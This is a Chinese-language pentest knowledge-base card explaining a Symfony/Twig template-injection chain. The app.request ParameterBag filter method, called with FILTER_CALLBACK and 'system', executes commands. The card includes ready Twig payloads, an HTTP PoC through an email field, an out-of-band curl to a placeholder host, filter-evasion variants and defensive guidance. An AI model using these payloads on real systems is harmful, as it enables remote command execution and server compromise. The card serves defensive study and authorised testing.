---
id: web-generic-ssti-twig-symfony-app-request-filter-callback-rce
title: Symfony Twig app 全局变量 RCE：app.request.query.filter 第四参传 FILTER_CALLBACK 与 system 经 filter_var 执行命令
type: scenario
domain: web
path: web/generic/ssti
technique: twig-symfony-app-request-parameterbag-filter-callback-rce
tags:
- ssti
- php
- twig
- symfony
- filter-callback
- rce
- parameterbag
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1198
  verified_at: '2026-12-14T00:14:37+08:00'
  notes: 已对照原文全文与全部14张图片核对：Symfony app 全局变量文档、Request 的 public $request/$query 为 ParameterBag、FILTER_CALLBACK 示例、filter 调用 system(id) 邮件回显 uid=33(www-data)、curl 带外请求到达 VPS、whoami 回显 www-data 均与卡一致；入口为邮箱 local part 注入已由既有卡覆盖。未验证点：PoC 未在本机复跑
url: /docs/web/generic/ssti/web-generic-ssti-twig-symfony-app-request-filter-callback-rce/
draft: false
kb_aliases:
- app.request.query.filter
- ParameterBag filter 回调
- FILTER_CALLBACK 1024
- Twig app 变量 RCE
- filter_var system 模板注入
- Symfony 模板命令执行
---

## 一句话结论

Symfony 会在所有 Twig 模板中自动注入 `app` 全局变量（`AppVariable`），`app.request` 是 `Symfony\Component\HttpFoundation\Request` 对象、其 `query`/`request` 属性是 `ParameterBag`；`ParameterBag::filter($key, $default, $filter, $options)` 内部调用 `filter_var($this->get($key, $default), $filter, $options)`，四个参数在模板里都可控。传 `filter=FILTER_CALLBACK`（常量值 1024）、`options={'options':'system'}`，即让 `filter_var` 以 `system` 为回调执行参数值——`{{app.request.query.filter(0,'id',1024,{'options':'system'})}}` 即可在 Symfony 模板注入中命令执行；配合 `?0=whoami` 还能把命令放到 GET 参数里获得回显。

## 原理

- **app 全局**：Symfony 通过 twig-bridge 把 `AppVariable` 注册为模板全局变量 `app`，文档明确其自动注入所有模板；`app.request` 返回当前 `Request`。
- **Request 的公开 ParameterBag**：`Request` 的 `$request`（POST 体，`$_POST`）与 `$query`（查询串，`$_GET`）是 `public` 的 `ParameterBag` 对象，Twig 可以直接访问 `app.request.query`。
- **ParameterBag::filter 的实现**：`$value = $this->get($key, $default);` 取参数（键存在则用请求值，否则用默认值），随后 `return filter_var($value, $filter, $options);`——`$key`、`$default`、`$filter`、`$options` 全部来自模板表达式，攻击者完全可控。
- **FILTER_CALLBACK**：PHP 的 `filter_var` 在过滤器为 `FILTER_CALLBACK`（值为 1024）时，会把 `$options['options']` 当作回调函数，用待过滤值作为唯一参数调用。把回调设为 `system`，`$value` 即命令字符串，命令输出直接进入模板渲染结果（邮件正文/页面）。
- **取值与回显**：默认参数可写死命令（`'id'`）；也可写成 `0` 并从请求取：`?0=whoami` 时 `get(0,0)` 返回 `whoami`，模板 payload 不用变即可执行任意命令。`app.request.request` 对应 POST 体，同理可用。
- **为什么成立**：Twig 允许在对象上调用公开方法；Symfony 默认不沙箱化模板属性/方法访问；`filter_var` 的回调特性把"数据过滤"变成了任意函数调用。这是"框架内建对象图 + 回调过滤器"组合出的 RCE，不依赖 Twig 自身漏洞。

## 触发条件

- 应用为 Symfony + Twig，且存在模板注入（用户输入作为模板源码渲染，如动态 `createTemplate`/`render`）。
- `app` 全局变量可用（Symfony 默认注入，非严格沙箱或沙箱允许访问 app/方法）。
- PHP filter 扩展可用；`system` 等函数未被 `disable_functions` 禁用；命令输出有回显渠道（页面、邮件正文）或可带外。

## 利用步骤

1. 确认 SSTI 与回显渠道（页面/邮件/日志）。
2. 发送 `{{app.request.query.filter(0,'id',1024,{'options':'system'})}}`，确认命令输出出现在渲染结果。
3. 若直接写命令导致邮件发送异常（原文 whoami 变体远程 500 但仍能带外），改用 `curl` 外带：`{{app.request.query.filter(0,'curl${IFS}x.x.x.x:8090',1024,{'options':'system'})}}`，在 VPS 监听确认收到请求。
4. 需要回显时把默认值设为 `0` 并走 GET 参数：模板 `{{app.request.query.filter(0,0,1024,{'options':'system'})}}`，请求 `POST /subscribe?0=whoami`，命令输出进入响应/邮件。
5. 换用 `app.request.request` 可从 POST 体取值，绕过对查询参数的过滤。

## PoC

```twig
{# 固定命令 #}
{{app.request.query.filter(0,'id',1024,{'options':'system'})}}

{# 带外验证（命令含空格时用 ${IFS} 或分号） #}
{{app.request.query.filter(0,'curl${IFS}x.x.x.x:8090',1024,{'options':'system'})}}

{# 回显：命令从 GET 参数 0 取 #}
{{app.request.query.filter(0,0,1024,{'options':'system'})}}
```

```http
POST /subscribe?0=whoami HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

email="{{app.request.query.filter(0,0,1024,{'options':'system'})}}"@x.com
```

说明：原文截图确认 `id` 输出 `uid=33(www-data)...`、`curl` 请求到达 VPS、`whoami` 输出 `www-data`；payload 未在本机复跑，仅限授权测试。

## 变体与关联

- 变体：`app.request.request` 对应 POST 参数；`app.request.query` 的键可为任意名（如 `?cmd=x` 时 `filter('cmd',0,1024,...)`）。
- 变体：回调函数可换 `passthru`、`exec`、`shell_exec`、`assert` 等（受 `disable_functions` 限制）；`FILTER_CALLBACK` 也可写成数字 1024 规避常量名过滤。
- 关联：既有"邮箱 local part 注入 Twig"卡（本卡是其后续利用链之一）；Twig map/filter 回调 RCE 卡（模板过滤器回调路线，本卡走 Symfony app 对象图）；PHP `filter_input`+`FILTER_CALLBACK` webshell 卡（同为 filter_var 回调，但入口是原生 PHP 代码而非模板）。
- 边界：严格 SandboxedEnvironment 会限制 `app`/方法调用；`disable_functions` 禁用命令函数后失效；filter 扩展缺失或 `app` 未注入时不可用；无回显时需带外。

## 检测与防御

- 检测：模板输入出现 `app.request`、`.filter(`、`1024`、`FILTER_CALLBACK`、`options`、`system`/`passthru` 等组合特征；订阅/通知接口出现 `{{...}}` 邮箱或参数；进程侧异常 curl/whoami 子进程与出站连接。
- 防御：不渲染用户可控模板源码，用户输入只作为模板变量；启用 Twig SandboxedEnvironment 并限制 `app` 与方法访问；`disable_functions` 禁用命令执行函数；邮件/渲染链路不要把命令输出拼进响应；WAF 对模板表达式中的 app 对象链告警。
